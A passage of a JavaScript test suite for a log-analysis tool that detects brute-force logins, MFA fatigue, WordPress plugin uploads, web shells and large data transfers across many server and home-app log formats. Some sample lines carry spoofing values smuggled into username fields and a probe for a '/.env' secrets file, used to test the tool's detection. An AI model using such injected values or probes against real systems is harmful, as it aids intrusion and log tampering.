    forti('event', 'system', 'action="logout" user="bob" severity="critical" attack="Training alert"')
  ].join('\n')).events;
  const match = q => events.filter(compile(q)).map(e => e.n);
  assert.deepEqual(match('alertname:="Training alert"'), [1, 3, 4, 5]);
  assert.deepEqual(match('alertseverity:=critical'), [1, 2]);
  assert.deepEqual(match('alertpriority:=1'), [5]);
  assert.equal(eventFieldFilter(events[0], 'alert', 'Training alert'), 'alertname:Training alert');
  assert.equal(eventFieldFilter(events[0], 'severity', 'critical'), 'alertseverity:critical');
  assert.equal(eventFieldFilter(events[3], 'severity', 'critical'), null);
  assert.equal(eventFieldFilter(events[4], 'severity', 'critical'), null);
  const narrowed = narrowEventQuery('alertseverity:=critical', eventFieldFilter(events[0], 'alert', 'Training alert'));
  assert.deepEqual(match(narrowed), [1]);
});

test('FortiGate traffic policy pivots match exact recorded IDs, including zero, without guessing missing IDs', () => {
  const traffic = (policy, action = 'accept') => forti('traffic', 'forward', `srcip=10.0.4.15 dstip=203.0.113.9 dstport=443 action="${action}" ${policy}`);
  const events = parseLogs([
    traffic('policyid=7'), traffic('policyid=70'), traffic('policyid=0', 'deny'),
    traffic('policyid=7', 'deny').replace('devname="FG1"', 'devname="FG2"'),
    traffic(''), traffic('policyid=7 policyid=70'),
    forti('event', 'system', 'action="logout" user="bob" policyid=7')
  ].join('\n')).events;
  const match = q => events.filter(compile(q)).map(e => e.n);
  assert.deepEqual(match('firewallpolicy:=7'), [1, 4]);
  assert.deepEqual(match('firewallpolicy:=0'), [3]);
  assert.deepEqual(match('firewallpolicy:>=7'), [1, 2, 4]);
  assert.equal(eventFieldFilter(events[0], 'policy', '7'), 'firewallpolicy:7');
  assert.equal(eventFieldFilter(events[2], 'policy', '0'), 'firewallpolicy:0');
  assert.equal(eventFieldFilter(events[4], 'policy', '7'), null);
  assert.equal(eventFieldFilter(events[5], 'policy', '7'), null);
  assert.deepEqual(match(narrowEventQuery('host:=FG2', eventFieldFilter(events[3], 'policy', '7'))), [4]);
});

const HA = 'homeassistant.components.http.ban] Login attempt or request with invalid authentication from';
const nextcloud = (message, app = 'core', more = {}) => JSON.stringify({ reqId: 'a1', level: 2, time: '2026-12-19T21:47:03+00:00', remoteAddr: '203.0.113.9', user: '--', app, message, ...more });
const jellyfin = says => `[2026-12-19 21:40:02.507 +01:00] [ERR] [31] Jellyfin.Server.Implementations.Users.UserManager: ${says}`;
const vaultwarden = (says, level = 'ERROR') => `[2026-12-19 21:55:12.118][vaultwarden::api::identity][${level}] ${says}`;

test('home servers: every app\'s logins are read, with their address and clock', () => {
  const see = line => { const e = one(line); return [e.fields.app, e.type, e.user, e.src, e.time.clock, e.host]; };
  const bad = 'Failed login', good = 'Successful login';
  assert.deepEqual(see(`2026-12-19 21:43:10.214 WARNING (MainThread) [${HA} host.example (203.0.113.9). Requested URL: '/auth/login_flow'. (Mozilla/5.0)`), ['Home Assistant', bad, undefined, '203.0.113.9', 'local', undefined]);
  assert.deepEqual(see(`2026-12-19 21:43:10 WARNING (MainThread) [${HA} 203.0.113.9`+'. '), ['Home Assistant', bad, undefined, '203.0.113.9', 'local', undefined]);
  assert.deepEqual(see(nextcloud('Login failed: bob (Remote IP: 203.0.113.9)')), ['Nextcloud', bad, 'bob', '203.0.113.9', 'abs', undefined]);
  assert.deepEqual(see(nextcloud('Login successful: "bob"', 'admin_audit')), ['Nextcloud', good, 'bob', '203.0.113.9', 'abs', undefined]);
  assert.deepEqual(see(jellyfin('Authentication request for "bob" has been denied (IP: "203.0.113.9").')), ['Jellyfin', bad, 'bob', '203.0.113.9', 'abs', undefined]);
  assert.equal(one(jellyfin('Authentication request for bob has been denied (IP: 203.0.113.9).')).time.time, Date.UTC(2026, 11, 19, 20, 40, 2, 507), 'its time zone counts');
  assert.deepEqual(see(jellyfin('Authentication request for "bob" has succeeded.')), ['Jellyfin', good, 'bob', undefined, 'abs', undefined]);
  assert.deepEqual(see(vaultwarden('Username or password is incorrect. Try again. IP: 203.0.113.9. Username: bob@home.example.')), ['Vaultwarden', bad, 'bob@home.example', '203.0.113.9', 'local', undefined]);
  assert.deepEqual(see(vaultwarden('User bob@home.example logged in successfully. IP: 2001:db8::9', 'INFO')), ['Vaultwarden', good, 'bob@home.example', '2001:db8::9', 'local', undefined]);
  for (const start of ['warn\t2026/12/19 21:40:02\tSYSTEM:\t', 'Warning,Connection,2026/12/19 21:40:02,bob,', 'Dec 19 21:40:02 nas Connection: ']) {
    assert.deepEqual(see(`${start}User [bob] from [203.0.113.9] failed to sign in to [DSM] via [password] due to authorization failure.`).slice(0, 5), ['Synology', bad, 'bob', '203.0.113.9', 'local'], start);
    assert.deepEqual(see(`${start}User [bob] from [203.0.113.9] logged in successfully via [DSM].`).slice(1, 4), [good, 'bob', '203.0.113.9'], start);
  }
  assert.deepEqual(see('2026-12-19T21:40:02+00:00 pve pvedaemon[812]: authentication failure; rhost=::ffff:203.0.113.9 user=root@pam msg=Authentication failure'), ['Proxmox', bad, 'root@pam', '203.0.113.9', 'abs', 'pve']);
  assert.deepEqual(see("Dec 19 21:40:02 pve pvedaemon[812]: <root@pam> successful auth for user 'root@pam'"), ['Proxmox', good, 'root@pam', undefined, 'local', 'pve']);
});

test('home servers: a typed name cannot fake an address or a login', () => {
  const see = line => { const e = one(line); return e && [e.type, e.src]; }, bad = ['Failed login', '203.0.113.9'];
  assert.deepEqual(see(nextcloud('Login failed: x (Remote IP: 10.0.0.1) (Remote IP: 203.0.113.9)')), bad);
  assert.equal(see(nextcloud('Login successful: "bob"'))[0], 'Other app message', 'only the auditing app says so');
  assert.equal(see(jellyfin('Authentication request for "x" has been denied (IP: "10.0.0.1")." has been denied (IP: "203.0.113.9").'))[0], 'Other app message', 'two answers, so neither is believed');
  assert.deepEqual(see(jellyfin('Authentication request for "x" has succeeded." has been denied (IP: "203.0.113.9").')), bad);
  assert.deepEqual(see(vaultwarden('Username or password is incorrect. Try again. IP: 203.0.113.9. Username: x logged in successfully. IP: 10.0.0.1.')), bad);
  assert.deepEqual(see('Dec 19 21:40:02 pve pvedaemon[8]: authentication failure; rhost=203.0.113.9 user=x rhost=10.0.0.1 msg=no such user'), bad);
  const fake = 'User [bob] from [10.0.0.1] logged in successfully via [DSM].';
  for (const line of [`Dec 19 21:40:02 web sshd[9]: Invalid user ${fake}`, `203.0.113.9 - - [19/Dec/2026:21:40:02 +0000] "GET /?${fake} HTTP/1.1" 200 5 "-" "${fake}"`, fake, `Dec 19 21:40:02 nas other: ${fake}`]) assert.notEqual(see(line)?.[0], 'Successful login', line);
});

test('home servers: other messages are listed, and made-up lines stay quick', () => {
  assert.equal(one('2026-12-19 21:43:10.214 INFO (MainThread) [homeassistant.core] Starting Home Assistant').type, 'Other app message');
  assert.equal(one(vaultwarden('Rocket has launched', 'INFO')).type, 'Other app message');
  assert.notEqual(one('{"message":"Login failed: bob (Remote IP: 203.0.113.9)","app":"core"}')?.parser, 'home', 'not without the fields Nextcloud always writes');
  for (const line of ['User ['.repeat(20000), nextcloud('Login failed: '.repeat(5000)), jellyfin('Authentication request for '.repeat(140)), `warn\t2026/12/19 21:40:02\t${':\tUser ['.repeat(600)}`, vaultwarden('Username or password is incorrect. Try again. IP: 1. Username: '.repeat(60))]) {
    const t = performance.now(); parseLogs(line); const ms = performance.now() - t; assert.ok(ms < 250, `${Math.round(ms)} ms: ${line.slice(0, 60)}`);
  }
});

test('one address guessing at a whole home server is one break-in, and the family is left alone', () => {
  const c = caseOf('homeserver'), s = c.storylines[0];
  assert.deepEqual(c.unparsed, []); assert.equal(c.storylines.length, 1); assert.equal(s.src, '203.0.113.90'); assert.equal(shortAnswer(c).title, 'This looks like a break-in');
  assert.match(c.findings.find(f => f.rule.id === 'success-after-fail').title, /"grandpa"/);
  assert.ok(!c.findings.some(f => /^192\.168\.|maria|sam/.test(f.key)));
  assert.ok(ids(analyze('2026-12-19T03:00:00Z web sshd[1]: Accepted password for bob from 192.0.2.4 port 5 ssh2')).includes('off-hours'), 'an office server still has working hours');
  for (const e of c.events) assert.doesNotMatch(describeEvent(e), /undefined|WARNING/);
});

test('a successful home-server login is not proof of guessing through a different app', () => {
  const failures = Array.from({ length: 3 }, (_, i) => jellyfin('Authentication request for "bob" has been denied (IP: "203.0.113.9").')
    .replace('21:40:02', '21:43:0' + (i + 1)));
  const win = nextcloud('Login successful: "bob"', 'admin_audit', { time: '2026-12-19T20:43:15+00:00' });
  const caseOfLines = lines => analyze(lines.join('\n'));
  const mixed = caseOfLines([...failures, win]);
  assert.ok(ids(mixed).includes('brute-force'), 'guessing from one source remains visible');
  assert.ok(!ids(mixed).includes('success-after-fail'), 'a different app accepted a login, not the one that refused it');
  const sshWin = '2026-12-19T20:43:15Z home sshd[8]: Accepted password for bob from 203.0.113.9 port 5 ssh2';
  assert.ok(!ids(caseOfLines([...failures, sshWin])).includes('success-after-fail'), 'a non-home app success is not proof about the home app');
  const failNext = i => nextcloud('Login failed: bob (Remote IP: 203.0.113.9)', 'core', { time: '2026-12-19T20:43:0' + i + '+00:00' });
  assert.ok(!ids(caseOfLines([failNext(4), ...failures, win])).includes('success-after-fail'), 'different apps cannot fill the threshold');
  const real = caseOfLines([failNext(4), ...failures, failNext(5), failNext(6), win]);
  const f = real.findings.find(f => f.rule.id === 'success-after-fail');
  assert.ok(f);
  assert.deepEqual(f.evidence.map(e => [e.n, e.fields.app]), [[1, 'Nextcloud'], [5, 'Nextcloud'], [6, 'Nextcloud'], [7, 'Nextcloud']]);
  assert.match(f.title, /Nextcloud/);
  assert.match(narrate(real.storylines.find(s => s.src === '203.0.113.9')).map(line => line.text).join(' '), /After failed logins to Nextcloud, bob logged in/);
  const knownHosts = i => `Dec 19 21:43:0${i} nas-one Connection: User [bob] from [203.0.113.9] failed to sign in to [DSM] via [password] due to authorization failure.`;
  const nasWin = 'Dec 19 21:43:10 nas-two Connection: User [bob] from [203.0.113.9] logged in successfully via [DSM].';
  const hosts = caseOfLines([knownHosts(1), knownHosts(2), knownHosts(3), nasWin]);
  assert.deepEqual(hosts.events.map(e => e.host), ['nas-one', 'nas-one', 'nas-one', 'nas-two']);
  assert.ok(!ids(hosts).includes('success-after-fail'), 'different named devices are not joined');
});

test('a successful login must follow failures on the same comparable clock', () => {
  const failures = Array.from({ length: 3 }, (_, i) => `Dec 19 21:43:0${i + 1} home sshd[8]: Failed password for bob from 203.0.113.9 port 5 ssh2`);
  const dated = '2000-12-19T21:43:10 home sshd[8]: Accepted password for bob from 203.0.113.9 port 5 ssh2';
  const mixed = analyze([...failures, dated].join('\n'));
  assert.deepEqual(mixed.events.map(e => clockGroup(e.time)), ['yearless', 'yearless', 'yearless', 'dated-local']);
  assert.ok(!ids(mixed).includes('success-after-fail'), 'placeholder year is not the real date');
  const sameClock = analyze([...failures, 'Dec 19 21:43:10 home sshd[8]: Accepted password for bob from 203.0.113.9 port 5 ssh2'].join('\n'));
  assert.ok(ids(sameClock).includes('success-after-fail'));
  const unknown = analyze([0, 1, 2, 3].map(i => JSON.stringify({ timestamp: `2026-12-19T21:43:0${i}Z`, event: 'login', status: i === 3 ? 'success' : 'failed', src: '203.0.113.9' })).join('\n'));
  const f = unknown.findings.find(f => f.rule.id === 'success-after-fail');
  assert.ok(f);
  assert.equal(f.confidence, 'medium', 'two missing account names do not establish the same account');
  assert.doesNotMatch(f.title, /undefined/);
  assert.match(f.summary, /incomplete account details/);
});

test('files opened with a guessed login are named, and only those', () => {
  const at = s => ({ time: `2026-12-19T21:47:${String(s).padStart(2, '0')}+00:00` });
  const fails = [1, 2, 3, 4, 5].map(s => nextcloud('Login failed: bob (Remote IP: 203.0.113.9)', 'core', at(s)));
  const win = nextcloud('Login successful: "bob"', 'admin_audit', at(10));
  const open = (path, s, more = {}) => nextcloud(`File with id "7" accessed: "${path}"`, 'admin_audit', { user: 'bob', ...at(s), ...more });
  const found = lines => analyze(lines.join('\n')).findings.find(f => f.rule.id === 'files-after-guess');

  const e = one(open('/Taxes "2025".pdf', 20));
  assert.deepEqual([e.type, e.category, e.user, e.src, e.fields.path], ['File accessed', 'data', 'bob', '203.0.113.9', '/Taxes "2025".pdf']);
  assert.equal(one(nextcloud('File accessed: "/a.txt"', 'admin_audit')).fields.path, '/a.txt', 'older versions leave out the id');
  assert.equal(one(nextcloud('File accessed: "/a.txt"')).type, 'Other app message', 'only the auditing app records files');

  const f = found([...fails, win, open('/a.pdf', 20), open('/a.pdf', 21), open('/b.pdf', 22)]);
  assert.equal(f.title, 'bob opened 2 files after the guessed login'); assert.equal(f.evidence.length, 3); assert.deepEqual(f.srcs, ['203.0.113.9']);
  assert.ok(!found([win, open('/a.pdf', 20)]), 'a normal login');
  assert.ok(!found([...fails, open('/a.pdf', 8), win]), 'opened before the login worked');
  assert.ok(!found([...fails, win, open('/a.pdf', 20, { remoteAddr: '192.168.1.5' })]), 'the owner, at home');
  assert.ok(!found([...fails, win, open('/a.pdf', 20, { user: 'ann' })]), 'another account');
  assert.ok(!found([...fails, win, open('/a.pdf', 20, { time: '2026-12-19 21:47:20' })]), 'a clock that can\'t be compared');
  assert.ok(!ids(analyze([win, open('/passwords backup.txt', 20)].join('\n'))).includes('sensitive-data'), 'people open their own files at home');

  // Any log that names the account, the address and the file works, with one finding per file.
  const json = (event, status, s, more) => JSON.stringify({ timestamp: at(s).time, event, status, user: 'bob', src: '203.0.113.9', ...more });
  const shared = [...[1, 2, 3, 4, 5].map(s => json('login', 'failed', s)), json('login', 'success', 10), json('file.download', 'success', 20, { path: '/hr/payroll.xlsx' })];
  assert.ok(found(shared)); assert.ok(!ids(analyze(shared.join('\n'))).includes('sensitive-data'));
});

test('the family server case says which files were opened', () => {
  const c = caseOf('homeserver'), s = c.storylines[0], f = c.findings.find(f => f.rule.id === 'files-after-guess');
  assert.deepEqual(f.evidence.map(e => e.user), ['grandpa', 'grandpa']); assert.ok(s.findings.includes(f));
  assert.match(narrate(s).map(l => l.text).join(' '), /grandpa then opened \/Family\/passport-scans\.pdf and \/Family\/bank-letters\.zip\./);
  assert.ok(responsePlan(s).some(p => /what data left/.test(p.text) && p.ids.includes(f.id)));
  assert.ok(attackPath(s).some(stop => stop.items.some(i => i.name === 'grandpa' && i.did.some(d => d.text === 'Files opened'))));
});

test('shared detection windows never combine yearless logs with actual dated-local events', () => {
  const line = (stamp, user, src = '203.0.113.9') => `${stamp} host sshd[8]: Failed password for ${user} from ${src} port 5 ssh2`;
  const yearless = i => 'Dec 19 21:43:0' + i;
  const dated = i => '2000-12-19T21:43:0' + i;
  const lines = [line(yearless(1), 'alice'), line(dated(2), 'bob'), line(yearless(3), 'carol')];
  const mixed = analyze(lines.join('\n'));
  assert.deepEqual(mixed.events.map(e => clockGroup(e.time)), ['yearless', 'dated-local', 'yearless']);
  assert.ok(!ids(mixed).includes('brute-force'));
  assert.ok(!ids(mixed).includes('spray'));
  const count = customRule({ id: 'training', name: 'Failed logins', query: 'type:="Failed login"', groupBy: 'src', threshold: 3, windowMin: 5 });
  assert.deepEqual(count.run(mixed.events), [], 'custom windows use the same clock guard');
  assert.deepEqual(count.run([mixed.events[0], mixed.events[2], { ...mixed.events[1], time: null }]), [], 'untimed rows cannot fill a window');
  const untimedCount = customRule({ id: 'training-all', name: 'Failed logins', query: 'type:="Failed login"', groupBy: 'src', threshold: 3, windowMin: 0 });
  assert.equal(untimedCount.run(mixed.events)[0].evidence.length, 3, 'non-windowed counts still include all matching events');
  const real = analyze([...lines, line(yearless(4), 'dan')].join('\n'));
  for (const rule of ['brute-force', 'spray']) assert.deepEqual(real.findings.find(f => f.rule.id === rule).evidence.map(e => e.n), [1, 3, 4], rule);
  assert.deepEqual(count.run(real.events)[0].evidence.map(e => e.n), [1, 3, 4]);
  const distinct = [line(yearless(1), 'alice', '203.0.113.1'), line(dated(2), 'alice', '203.0.113.2'), line(yearless(3), 'alice', '203.0.113.3')];
  assert.ok(!ids(analyze(distinct.join('\n'))).includes('distributed'));
  const same = analyze([...distinct, line(yearless(4), 'alice', '203.0.113.4')].join('\n'));
  assert.deepEqual(same.findings.find(f => f.rule.id === 'distributed').evidence.map(e => e.n), [1, 3, 4]);
  const block = (stamp, port) => `${stamp} fw kernel: [UFW BLOCK] IN=eth0 OUT= SRC=203.0.113.9 DST=192.0.2.10 PROTO=TCP SPT=40000 DPT=${port}`;
  const ports = [block(yearless(1), 1), block(dated(2), 2), block(yearless(3), 3), block(dated(4), 4), block(yearless(5), 5)];
  assert.ok(!ids(analyze(ports.join('\n'))).includes('port-sweep'));
  const actualPorts = analyze([...ports, block(yearless(6), 6), block(yearless(7), 7)].join('\n'));
  assert.deepEqual(actualPorts.findings.find(f => f.rule.id === 'port-sweep').evidence.map(e => e.n), [1, 3, 5, 6, 7]);
  const anchored = parseLogs([line(yearless(1), 'alice'), line('2000-12-19T21:43:02Z', 'bob'), line(yearless(3), 'carol')].join('\n'), { syslogYear: 2000 });
  assert.ok(anchored.events.every(e => clockGroup(e.time) === 'abs'));
  assert.deepEqual(RULES.find(r => r.id === 'brute-force').run(anchored.events, DEFAULTS)[0].evidence.map(e => e.n), [1, 2, 3], 'explicitly anchored UTC can be combined');
});

test('MFA window evidence does not attach sent prompts or an approval from another clock', () => {
  const event = (line, stamp, n) => ({ ...one(line), n, time: parseTimestamp(stamp) });
  const refuse = i => event(deny('00:00'), 'Dec 19 21:43:0' + i, i);
  const sent = event(okta('00:00', 'system.push.send_factor_verify_push'), '2000-12-19T21:43:00', 4);
  const win = event(okta('00:00', 'user.session.start'), '2000-12-19T21:43:05', 5);
  const refs = [refuse(1), refuse(2), refuse(3)], all = [...refs, sent, win];
  const prompts = RULES.find(r => r.id === 'mfa-prompts'), approval = RULES.find(r => r.id === 'mfa-worn-down');
  assert.deepEqual(prompts.run(all, DEFAULTS)[0].evidence.map(e => e.n), [1, 2, 3]);
  assert.deepEqual(approval.run(all, DEFAULTS), []);
  const proven = [...refs, { ...sent, time: parseTimestamp('Dec 19 21:43:00') }, { ...win, time: parseTimestamp('Dec 19 21:43:05') }];
  assert.deepEqual(prompts.run(proven, DEFAULTS)[0].evidence.map(e => e.n), [4, 1, 2, 3]);
  assert.deepEqual(approval.run(proven, DEFAULTS)[0].evidence.map(e => e.n), [1, 2, 3, 5]);
});

const wp = (request, status, s = 0, { ip = '203.0.113.9', site = '', user = '-' } = {}) => `${site}${ip} - ${user} [21/Dec/2026:02:${String(10 + Math.floor(s / 60))}:${String(s % 60).padStart(2, '0')} +0000] "${request} HTTP/1.1" ${status} 100 "-" "Mozilla/5.0"`;
const LOGIN = 'POST /wp-login.php', UPLOAD = 'POST /wp-admin/update.php?action=upload-plugin', wrong = (n, more) => Array.from({ length: n }, (_, i) => wp(LOGIN, 200, i, more));

test('WordPress access log responses are requests, never authentication outcomes', () => {
  for (const status of [200, 302, 401, 403, 429]) {
    const e = one(wp(LOGIN, status));
    assert.deepEqual([e.type, e.category, e.fields.app, e.fields.wpLogin, e.fields.status, e.user], ['Web request', 'web', 'WordPress', true, status, undefined]);
    assert.match(describeEvent(e), /Login result unknown/);
    assert.doesNotMatch(describeEvent(e), /logged in|wrong password|and failed/);
  }
  assert.equal(one(wp('POST /blog/wp-login.php?action=login', 302)).fields.wpLogin, true);
  for (const [request, status] of [['GET /wp-login.php', 200], ['GET /wp-login.php?action=logout', 302], ['POST /wp-login.php?action=lostpassword', 302], ['POST /wp-login.php?action=postpass', 302], [LOGIN, 404], [LOGIN, 301], [LOGIN, 500], ['POST /search?next=/wp-login.php', 302], ['POST /wp-login.php.bak', 200]]) {
    const e = one(wp(request, status)); assert.equal(e.type, 'Web request'); assert.equal(e.fields.wpLogin, undefined, `${request} ${status}`);
  }
  const iis = parseLogs('#Fields: date time cs-method cs-uri-stem cs-uri-query c-ip sc-status\n2026-12-21 02:10:00 POST /wp-login.php - 203.0.113.9 302').events[0];
  assert.deepEqual([iis.type, iis.fields.app, iis.fields.wpLogin], ['Web request', 'WordPress', true]);
});

test('WordPress review leads preserve login request scope without password or account claims', () => {
  const scan = raw => analyze(typeof raw === 'string' ? raw : raw.join('\n'));
  const found = raw => scan(raw).findings.find(f => f.rule.id === 'wp-login-review');
  const lines = [...wrong(6), wp(LOGIN, 302, 20)], c = scan(lines), f = found(lines);
  assert.deepEqual(f.evidence.map(e => e.n), [1,2,3,4,5,6,7]);
  assert.equal(f.severity, 2); assert.match(f.summary, /1 redirect.*does not show whether anyone logged in/);
  assert.ok(!ids(c).some(id => ['success-after-fail','brute-force','spray','distributed'].includes(id)));
  assert.equal(c.events.filter(e => e.category === 'auth').length, 0);
  assert.equal(c.storylines.length, 0);
  const answer = shortAnswer(c); assert.equal(answer.title, 'WordPress requests worth checking'); assert.match(answer.text, /do not confirm logins/);
  assert.doesNotMatch(answer.next.join(' '), /reset|delete|block|remove/i);
  assert.ok(!found([wp(LOGIN, 302, 20), wp(LOGIN, 200, 30)]), 'a user retrying');
  assert.ok(!found([wp(LOGIN, 200, 0),wp(LOGIN, 429, 1, {ip:'198.51.100.7'}),wp(LOGIN, 302, 2)]));
  assert.ok(!found([wp(LOGIN, 200, 0, {site:'a.example '}),wp(LOGIN, 403, 1, {site:'b.example '}),wp(LOGIN, 302, 2, {site:'a.example '})]));
  assert.ok(!found([wp(LOGIN, 200, 0),wp('POST /blog/wp-login.php', 403, 1),wp(LOGIN, 302, 2)]));
  assert.ok(!found(joinLogInputs([wrong(2).join('\n'),wp(LOGIN,302,20)])), 'separate unnamed sites cannot meet threshold');
  assert.ok(found(joinLogInputs([wrong(2,{site:'a.example '}).join('\n'),wp(LOGIN,302,20,{site:'a.example '})])));
  const ssh = [1,2,3,4,5,6].map(s => `2026-12-21T02:10:0${s}Z web sshd[8]: Failed password for root from 203.0.113.9 port 5 ssh2`);
  assert.ok(!scan([...ssh, wp(LOGIN,302,20)]).findings.some(f => f.rule.id === 'success-after-fail'), 'HTTP redirect is not SSH success');
});

test('opening a WordPress login page is not a scan on its own', () => {
  const scan = lines => ids(analyze(lines.join('\n'))).includes('web-scan');
  for (const status of [200,302,401,403,429]) assert.ok(!scan([wp('GET /wp-login.php',200), wp(LOGIN,status,5)]), 'ordinary form response');
  assert.ok(scan([wp('GET /wp-login.php', 404)]), 'looking for WordPress where there is none');
  assert.ok(scan([wp('GET /wp-login.php', 200), wp('GET /.env', 404, 5)]), 'looking for more than the login page');
});

test('WordPress code request review requires exact earlier repeated requests and a redirect', () => {
  const scan = raw => analyze(typeof raw === 'string' ? raw : raw.join('\n'));
  const found = raw => scan(raw).findings.find(f => f.rule.id === 'site-changed');
  const win = wp(LOGIN, 302, 20), start = [...wrong(6), win], on = 'GET /wp-admin/plugins.php?action=activate&plugin=seo-helper%2Fseo-helper.php&_wpnonce=1';
  const full = [...start, wp(UPLOAD, 200, 30), wp(on,302,40)], f = found(full);
  assert.deepEqual(f.evidence.map(e => e.n), [4,5,6,7,8,9]);
  assert.deepEqual(f.triggerLines, [8,9]); assert.equal(f.severity,2);
  assert.match(f.summary,/seo-helper.*Login or installation is not confirmed/);
  assert.ok(f.evidence.every(e => e.category === 'web'));
  assert.equal(scan(full).storylines.length,0);
  assert.ok(!scan(full).findings.some(f => f.rule.id === 'success-after-fail'));
  assert.doesNotMatch(f.rule.next.join(' '), /delete|remove|reset/i);
  for (const request of ['POST /wp-admin/theme-editor.php','POST /wp-admin/update.php?action=upload-theme','GET /wp-admin/update.php?action=install-plugin&plugin=x']) assert.ok(found([...start,wp(request,200,30)]));
  assert.ok(!found([win,wp(UPLOAD,200,30)]));
  assert.ok(!found([...wrong(6),wp(UPLOAD,200,10),win]));
  assert.ok(!found([...start,wp(UPLOAD,200,20)]), 'equal time does not prove order');
  assert.ok(!found([wp(LOGIN,200,20),wp(LOGIN,403,20),wp(LOGIN,429,20),win,wp(UPLOAD,200,30)]), 'equal-time earlier records cannot supply threshold');
  assert.ok(!found([...start,wp(UPLOAD,403,30)]));
  assert.ok(!found([...start,wp(UPLOAD,200,30,{ip:'198.51.100.7'})]));
  assert.ok(!found([...start,wp('POST /blog/wp-admin/update.php?action=upload-plugin',200,30)]));
  assert.ok(!found(joinLogInputs([start.join('\n'),wp(UPLOAD,200,30)])), 'unnamed website in another input');
  const a = {site:'a.example '}, b = {site:'b.example '};
  assert.ok(!found([...wrong(6,a),wp(LOGIN,302,20,b),wp(UPLOAD,200,30,a)]));
  assert.ok(found(joinLogInputs([[...wrong(6,a),wp(LOGIN,302,20,a)].join('\n'),wp(UPLOAD,200,30,a)])));
  for (const request of ['GET /wp-admin/theme-editor.php','GET /wp-admin/plugins.php','POST /wp-admin/post.php','GET /wp-admin/update.php?action=upgrade-plugin&plugin=x']) assert.ok(!found([...start,wp(request,200,30)]));
});

test('bakery access logs distinguish suspicious requests from confirmed account access or installation', () => {
  const c = caseOf('wordpress'), s = c.storylines[0];
  assert.deepEqual(c.findings.map(f => f.id).sort(), ['site-changed:203.0.113.58','web-exploit:203.0.113.58','web-shell:203.0.113.58','wp-login-review:192.0.2.77','wp-login-review:203.0.113.58']);
  assert.deepEqual(c.storylines.map(x => x.src), ['203.0.113.58']); assert.equal(c.unparsed.length,0);
  assert.ok(!s.findings.some(f => ['wp-login-review','site-changed','success-after-fail'].includes(f.rule.id)));
  const told = narrate(s).map(l => l.text).join(' ');
  assert.match(told,/execution is not confirmed/);
  assert.doesNotMatch(told,/guessing worked|logged in|added code/);
  const plan = responsePlan(s).map(p => p.text).join(' ');
  assert.doesNotMatch(plan,/Change every WordPress administrator|Delete the plugin|Delete the web shell/);
  assert.match(plan,/If an unauthorized web shell is confirmed, preserve a copy/);
  assert.deepEqual(attackPath(s).map(stop => stop.items.map(i => [i.name,i.did.map(d => d.text).sort()])), [[['203.0.113.58',[]]],[['Website',['Exploit request','Shell request']]]]);
  const answer = shortAnswer(c); assert.equal(answer.title,'Suspicious website requests'); assert.match(answer.text,/do not confirm/);
  const practice = SCENARIOS.find(x=>x.id==='wordpress');
  assert.equal(practice.questions[1].a,'no'); assert.match(practice.questions[1].why,/do not record/);
});

const transferLine = (time, bytes, path = '/training/report', status = 200, src = '203.0.113.9') => JSON.stringify({
  timestamp: time, remote_addr: src, request_method: 'GET', request_uri: path, status, body_bytes_sent: bytes
});

test('web transfer windows do not total bytes from different or unknown clocks', () => {
  const lines = [
    transferLine('Dec 19 21:43:01', 60e6, '/yearless'),
    transferLine('2000-12-19T21:43:02', 60e6, '/dated'),
    transferLine('not a date', 60e6, '/untimed'),
    transferLine('Dec 19 21:43:03', 60e6, '/error', 404),
    transferLine('Dec 19 21:43:04', 60e6, '/different-client', 200, '203.0.113.10')
  ];
  const real = analyze(lines.join('\n'));
  assert.deepEqual(real.events.map(e => clockGroup(e.time)), ['yearless', 'dated-local', null, 'yearless', 'yearless']);
  assert.ok(!ids(real).includes('exfil-web'), 'no comparable clock has the minimum 100 MB');
});

test('web transfer windows can find a real same-clock total across intervening other-clock lines', () => {
  const lines = [
    transferLine('2026-12-19T21:43:01Z', 60e6, '/actual-a'),
    transferLine('2026-12-19T21:43:02', 90e6, '/local-other'),
    transferLine('2026-12-19T21:43:03Z', 60e6, '/actual-b'),
    transferLine('2026-12-19T22:44:05Z', 20e6, '/too-late'),
    transferLine('2026-12-19T21:43:04Z', 40e6, '/failed', 500)
  ];
  const r = analyze(lines.join('\n'));
  const f = r.findings.find(f => f.rule.id === 'exfil-web');
  assert.ok(f);
  assert.deepEqual(f.evidence.map(e => e.n), [1, 3]);
  assert.match(f.title, /^120 MB /);
  assert.match(f.summary, /2 responses totalling 120\.0 MB/);
  assert.doesNotMatch(f.summary, /local-other|too-late|failed/);
  // Two groups qualify: choose the greater observed total, not a sum of clocks.
  const stronger = analyze([...lines, transferLine('2026-12-19T21:43:03', 70e6, '/local-b')].join('\n')).findings.find(f => f.rule.id === 'exfil-web');
  assert.deepEqual(stronger.evidence.map(e => e.n), [2, 6]);
  assert.match(stronger.title, /^160 MB /);
  const yearless = analyze([
    transferLine('Dec 19 21:43:01', 55e6, '/first'),
    transferLine('2000-12-19T21:43:02', 10e6, '/actual-date'),
    transferLine('Dec 19 21:43:03', 55e6, '/second')
  ].join('\n')).findings.find(f => f.rule.id === 'exfil-web');
  assert.deepEqual(yearless.evidence.map(e => e.n), [1, 3]);
  assert.match(yearless.title, /^110 MB /);
});

const pgLine = (s, pid, msg, who = '[unknown]@[unknown] ', zone = 'UTC') => `2026-12-21 02:${String(10 + Math.floor(s / 60))}:${String(s % 60).padStart(2, '0')}.120 ${zone} [${pid}] ${who}${msg}`;
const pgOpen = (s, pid, ip = '203.0.113.9') => pgLine(s, pid, `LOG:  connection received: host=${ip} port=50122`);
const pgWrong = (n, user = 'postgres') => Array.from({ length: n }, (_, i) => [pgOpen(i, 100 + i), pgLine(i, 100 + i, `FATAL:  password authentication failed for user "${user}"`, `${user}@shop `)]).flat();
const pgIn = (s, pid, ip, user = 'postgres') => [pgOpen(s, pid, ip), pgLine(s, pid, `LOG:  connection authorized: user=${user} database=shop application_name=psql SSL enabled (protocol=TLSv1.3)`, `${user}@shop `)];
const pgRun = (s, pid, sql, user = 'postgres') => pgLine(s, pid, `LOG:  statement: ${sql}`, `${user}@shop `);
const pgFind = (lines, id) => analyze(lines.join('\n')).findings.find(f => f.rule.id === id);

test('PostgreSQL logs are read with each usual start of a line', () => {
  const [, bad] = parseLogs(pgWrong(1).join('\n')).events;
  assert.deepEqual([bad.type, bad.outcome, bad.user, bad.src, bad.time.clock, bad.host], ['Failed login', 'failure', 'postgres', '203.0.113.9', 'abs', undefined]);
  const [, ok] = parseLogs(pgIn(5, 7).join('\n')).events;
  assert.deepEqual([ok.type, ok.user, ok.src, ok.fields.database], ['Successful login', 'postgres', '203.0.113.9', 'shop']);
